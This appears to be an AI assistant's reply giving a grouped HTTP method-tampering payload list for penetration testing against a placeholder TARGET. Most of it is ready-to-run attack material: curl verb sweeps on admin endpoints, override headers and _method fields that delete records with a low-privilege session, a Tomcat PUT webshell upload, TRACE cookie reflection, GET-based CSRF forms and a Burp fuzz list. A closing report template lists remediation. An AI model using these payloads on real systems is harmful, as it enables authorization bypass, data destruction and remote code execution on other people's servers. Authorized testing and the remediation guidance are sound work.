Here is the **HTTP Methods and Bypass payload/reference list** in the same grouped plain-text format as the previous lists. Replace `TARGET` with your target and `LOWPRIV` with a low-privilege session cookie/token.

**Core rule before testing:** HTTP method tampering is not only about “send a different verb.” The real question is **whether authorization or routing is bound to the verb**. A server that returns 403 on `GET /admin` but 200 on `HEAD /admin` is a verb-based auth bypass, not a normal 403. Always compare the **status code, response body, and side effects** across every verb — do not rely on status alone.

---

## 1. Supported Method Enumeration — Baseline

Before bypassing, map which methods the endpoint actually accepts. `OPTIONS` is a starting hint but is often misleading or incomplete.

**OPTIONS discovery:**

```text
OPTIONS /admin HTTP/1.1
Host: TARGET
```

Check the `Allow` header:

```text
Allow: GET, HEAD, POST, PUT, DELETE, PATCH, OPTIONS
```

**Full verb sweep (curl):**

```bash
for m in GET HEAD POST PUT PATCH DELETE OPTIONS TRACE TRACK CONNECT PROPFIND COPY MOVE LOCK UNLOCK MKCOL FOO; do
  code=$(curl -sk -o /dev/null -w '%{http_code} %{size_download}' -X "$m" "http://TARGET/admin/users")
  printf '%-10s -> %s\n' "$m" "$code"
done
```

**Auth-required endpoint comparison (no credentials):**

```bash
for m in GET HEAD POST PUT PATCH DELETE OPTIONS; do
  curl -sk -o /dev/null -w "%-7s %{http_code}\n" -X "$m" "http://TARGET/admin/secret"
done
```

If `GET` returns 401 but `HEAD` or `OPTIONS` returns 200, you have a verb-based auth bypass candidate.

**Arbitrary / non-standard verbs:**

```text
FOO /admin/users HTTP/1.1
BAR /admin/users HTTP/1.1
JEFF /admin/users HTTP/1.1
TEST /admin/users HTTP/1.1
FOOBAR /admin/users HTTP/1.1
```

Some servers route any unrecognized method to the same handler as `GET`, bypassing method-specific ACLs.

Source: PortSwigger method enumeration with Intruder; HackTricks verb fuzzing list (`GET, HEAD, POST, PUT, DELETE, CONNECT, OPTIONS, TRACE, PATCH, INVENTED, HACK`); Decepticon verb sweep.

---

## 2. Direct Method Change — 403 / 401 Bypass

When authorization is applied only to the “intended” method, switch verbs while keeping the path, headers, and body constant. Move body parameters into the query string when switching to `GET`.

```text
GET /admin → 403
POST /admin → 200
PUT /admin → 200
PATCH /admin → 200
DELETE /admin → 200
OPTIONS /admin → 200 (may leak allowed methods)
HEAD /admin → 200 (same as GET but no body)
TRACE /admin → 200 (may reflect headers — XST)
```

Source: premortem 401/403 playbook direct method change table; WSTG-INPV-03 step 2.

---

## 3. Method Override Headers — The Highest-Yield Bypass Class

The application overrides the real method with a header value **after** the WAF/auth layer has already classified the request as `POST` or `GET` (allowed).

**Common override header names:**

```text
X-HTTP-Method-Override: DELETE
X-HTTP-Method-Override: PUT
X-HTTP-Method-Override: PATCH
X-HTTP-Method-Override: GET
X-HTTP-Method: DELETE
X-HTTP-Method: PUT
X-Method-Override: POST
X-Method-Override: DELETE
X-Original-Method: DELETE
X-Original-Method: PUT
```

**Proxy blocks by method, backend reads override header:**

```http
GET /admin HTTP/1.1
Host: TARGET
X-HTTP-Method-Override: PUT
```

The proxy sees `GET /admin` and allows it; the backend routes it as `PUT /admin`.

**POST with override to DELETE (auth layer sees POST):**

```bash
curl -sk -X POST "http://TARGET/api/v1/users/9001" \
  -H 'X-HTTP-Method-Override: DELETE' \
  -H "Authorization: Bearer $LOWPRIV_JWT" -i
```

**Header name sweep (all override variants):**

```bash
for h in 'X-HTTP-Method-Override' 'X-HTTP-Method' 'X-Method-Override' 'X-Original-Method'; do
  curl -sk -X POST -H "$h: DELETE" "http://TARGET/admin/users/1337" \
    -o /dev/null -w "%-26s %{http_code}\n" -H "Cookie: session=$LOWPRIV"
done
```

Source: WSTG-INPV-03 step 4 override header list; Decepticon override header sweep and exploit PoCs; grpc-gateway CVE-2026-37236: `X-HTTP-Method-Override` rewrites the method before routing, bypassing upstream WAF method ACLs.

---

## 4. Body-Based Method Override (`_method`)

Rails, Laravel, Symfony, and Express `method-override` read `_method` from a form body. The auth layer sees a `POST`; the framework dispatches `DELETE`/`PUT`/`PATCH`.

**POST body with `_method`:**

```bash
curl -sk -X POST "http://TARGET/posts/42" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data '_method=DELETE' -b "session=$LOWPRIV"
```

**GET with `_method` (legacy frameworks):**

```bash
curl -sk "http://TARGET/admin/delete?_method=DELETE&id=42" -b "session=$LOWPRIV"
```

**Form-body variants:**

```text
_method=DELETE
_method=PUT
_method=PATCH
_method=POST
```

Source: Decepticon `_method` curl examples and bypass pattern table; OpenEMR fix: Symfony’s HTTP method override meant a POST could claim to be PUT/PATCH/DELETE and skip POST-only checks.

---

## 5. HEAD Bypass — Highest-Yield Auth Bypass

`HEAD` must be treated like `GET` minus the body per RFC 9110, but middleware often short-circuits auth on `HEAD`. Response headers and status still leak data even with no body.

**HEAD read of protected response headers:**

```bash
curl -sk -I -X HEAD "http://TARGET/admin/export.csv"
```

**HEAD triggers admin action without auth:**

```bash
curl -sk -I -X HEAD "http://TARGET/admin/cache/flush" -o /dev/null -w '%{http_code}\n'
```

**Detection pattern:**

```text
GET /admin → 401/403
HEAD /admin → 200 with Content-Length, ETag, Set-Cookie, Location
```

`HEAD` is also quieter for scanning because it produces no response body.

Source: Decepticon HEAD bypass section; HackTricks note: a 200 on `HEAD` with `Content-Length: 55` means `HEAD` reaches the data.

---

## 6. OPTIONS Bypass and Method Leak

`OPTIONS` can disclose enabled methods and sometimes reaches the handler without auth.

```bash
curl -sk -X OPTIONS "http://TARGET/api/admin" -i | grep -iE 'allow|access-control-allow-methods'
```

```text
OPTIONS * HTTP/1.1
Host: TARGET
```

Discloses server-wide enabled methods:

```bash
curl -X OPTIONS -i http://TARGET/* | grep -i allow
```

If `OPTIONS /admin` returns 200 while `GET /admin` returns 403, try every method listed in the `Allow` header.

Source: Decepticon OPTIONS leak + CORS pivot.

---

## 7. TRACE / TRACK and XST

If `TRACE` is enabled, the server echoes the request, including headers added by intermediaries and any `Cookie` header. In legacy XSS chains, this enables Cross-Site Tracing (XST) to read `HttpOnly` cookies.

```http
TRACE / HTTP/1.1
Host: TARGET
X-Stolen: cookie-via-XSS
```

```bash
curl -sk -X TRACE "http://TARGET/" -H 'X-Stolen: cookie-via-XSS' -i
```

**TRACK** is the IIS variant:

```text
TRACK / HTTP/1.1
```

Source: Decepticon TRACE/XST PoC and chain table; HackTricks TRACE note.

---

## 8. WebDAV and File-Write Verbs — Direct RCE

Misconfigured IIS/Apache/Tomcat with WebDAV enabled accepts `PUT`, `PROPFIND`, `COPY`, `MOVE`, and `MKCOL`. `PUT` can write an executable file into the web root.

**Tomcat PUT → JSP webshell (CVE-2017-12615 family):**

```bash
curl -sk -X PUT "http://TARGET/uploads/shell.jsp/" \
  --data-binary @shell.jsp \
  -H 'Content-Type: application/octet-stream' -i
```

The trailing slash on the URI defeats the JSP filter on vulnerable Tomcats.

**WebDAV verb sweep:**

```text
PUT /uploads/shell.jsp/
PROPFIND /uploads/
COPY /uploads/a.txt
MOVE /uploads/a.txt
MKCOL /uploads/newdir/
LOCK /uploads/
UNLOCK /uploads/
```

Source: Decepticon WebDAV verbs and Tomcat PUT PoC.

---

## 9. Arbitrary and Invalid Methods — WAF / ACL Bypass

Many ACLs and WAF rule sets only check `GET` and `POST`. Any other verb may bypass them.

```text
FOO /admin HTTP/1.1
BAR /admin HTTP/1.1
CONNECT /admin HTTP/1.1
PROPFIND /admin HTTP/1.1
MOVE /admin HTTP/1.1
GETS /admin HTTP/1.1
INVENTED /admin HTTP/1.1
HACK /admin HTTP/1.1
```

Source: Decepticon arbitrary verb PoC; premortem custom/invalid methods table; HackTricks `INVENTED`, `HACK` list.

---

## 10. Framework and Configuration-Specific Bypass Patterns

**`.htaccess` `Limit` / `LimitExcept` rules** often list only `GET POST`. Any other verb is unrestricted.

```text
<Limit GET POST>require valid-user</Limit>
```

Try `HEAD`, `PUT`, `PATCH`, `DELETE`, custom verb.

**Tomcat `<http-method>` security constraint** only constrains listed verbs — CVE-2017-12615, CVE-2009-3548 family.

**Spring `@RequestMapping` without `method=`** accepts every verb; `@GetMapping`/`@PostMapping` constrain.

**Express `app.all(path, handler)`** answers every method.

**WAF gating on `GET`/`POST` only** — send the payload as `PATCH` or `FOO`.

Source: Decepticon “Why it works” section.

---

## 11. CSRF Bypass via Verb Tampering

When a POST request carries a CSRF token, some applications only enforce CSRF validation on specific methods. Switching to `GET` or another verb can bypass the protection entirely.

```html
<img src="https://TARGET/change-email?email=attacker@evil.example">
```

```html
<form action="https://TARGET/action" method="GET">
  <input name="email" value="attacker@evil.example">
</form>
```

If the endpoint accepts `GET` and still changes state, the CSRF token check on `POST` is moot.

Source: search result on CSRF token bypass via verb tampering.

---

## 12. Burp Intruder Payload List — Direct Load

Load these lines into Intruder’s Simple list, targeting the **request method** position. Use `Grep - Match` rules: `200 OK`, `Content-Length`, `Allow:`, `Set-Cookie`.

```text
GET
HEAD
POST
PUT
PATCH
DELETE
OPTIONS
TRACE
TRACK
CONNECT
PROPFIND
COPY
MOVE
LOCK
UNLOCK
MKCOL
FOO
BAR
JEFF
TEST
FOOBAR
INVENTED
HACK
GETS
XYZ
```

For **override header fuzzing**, set the injection point to the header value or header name:

```text
X-HTTP-Method-Override: DELETE
X-HTTP-Method-Override: PUT
X-HTTP-Method-Override: PATCH
X-HTTP-Method: DELETE
X-Method-Override: POST
X-Original-Method: DELETE
_method=DELETE
_method=PUT
_method=PATCH
```

**Intruder strategy:** first sweep the method position on a 403 endpoint. If `HEAD` or `OPTIONS` returns 200, you have a candidate. Then test override headers on a low-privilege `POST` endpoint. Do not rely on `OPTIONS` alone — PortSwigger notes it is often misleading or incomplete.

---

## 13. Final Report Template

**Title**
HTTP Method Tampering in `[endpoint]` leading to `[authorization bypass / data disclosure / privilege escalation]`

**Severity**
`[High / Critical]` — High when it reads protected data or performs admin actions; Critical when it reaches privilege escalation or RCE.

**Summary**
The endpoint at `[endpoint]` enforces authorization only for a subset of HTTP methods. By reissuing the request with `[HEAD / X-HTTP-Method-Override / arbitrary verb]`, an unauthenticated or low-privilege attacker can reach the handler and perform `[action]`.

**Affected Asset**
- URL: `https://[target]/[path]`
- Intended method: `[GET / POST]`
- Bypass method used: `[HEAD / OPTIONS / X-HTTP-Method-Override / _method / arbitrary verb]`
- Auth layer: `[WAF / reverse proxy / framework middleware]`

**Steps to Reproduce**
1. Request `GET [endpoint]` without credentials → observe `401/403`.
2. Reissue the same request with `[HEAD / OPTIONS / FOO]` → observe `200` and data/side effect.
3. Or send `POST` with `X-HTTP-Method-Override: DELETE` and a low-privilege session → observe the protected record is deleted.
4. Confirm the state change or data disclosure in a second request.

**Impact**
- Read protected data via `HEAD` response headers or `OPTIONS` leak.
- Perform admin-only state changes via method override after auth.
- Delete or modify other tenants’ resources (BFLA via method).
- WAF bypass: send the payload as `PATCH` or an arbitrary verb.
- WebDAV `PUT` → webshell on misconfigured IIS/Tomcat.

**Remediation**
- Enforce authorization **before** method routing and method override processing.
- Do not trust `X-HTTP-Method-Override` / `_method` from untrusted clients; disable override middleware if not required.
- Apply the same ACL to every method that reaches a handler; do not bind authorization to a `(path, verb)` pair alone.
- Disable `TRACE`/`TRACK` unless explicitly required.
- Restrict WebDAV verbs at the server/proxy layer.
- Reject arbitrary verbs at the reverse proxy; allowlist only required methods.

**References**
- WSTG-INPV-03: Testing for HTTP Verb Tampering.
- PortSwigger: Identifying supported HTTP methods with Burp Suite.
- HackTricks: 401/403 Bypasses — HTTP Verb/Method Fuzzing.
- Decepticon: HTTP Verb / Method Tampering skill.
- grpc-gateway CVE-2026-37236 (`X-HTTP-Method-Override` method rewrite bypassing WAF ACLs).

---

**Sources used for this reference**
WSTG-INPV-03 HTTP Verb Tampering guide (override headers, arbitrary verbs, step-by-step method replay); HackTricks 401/403 Bypasses (verb fuzzing, HEAD leak, TRACE); Decepticon HTTP Verb / Method Tampering skill (override headers, `_method`, HEAD bypass, WebDAV, arbitrary verbs, chains); PortSwigger “Identifying supported HTTP methods with Burp Suite”; premortem 401/403 playbook (direct method change, override headers, custom methods); ADWMC 401/403 bypass quick reference (method/header/URL-rewrite matrix); CVE-2026-37236 grpc-gateway `X-HTTP-Method-Override` bypass; OpenEMR Symfony method-override fix (POST claiming PUT/PATCH/DELETE skips POST-only checks).
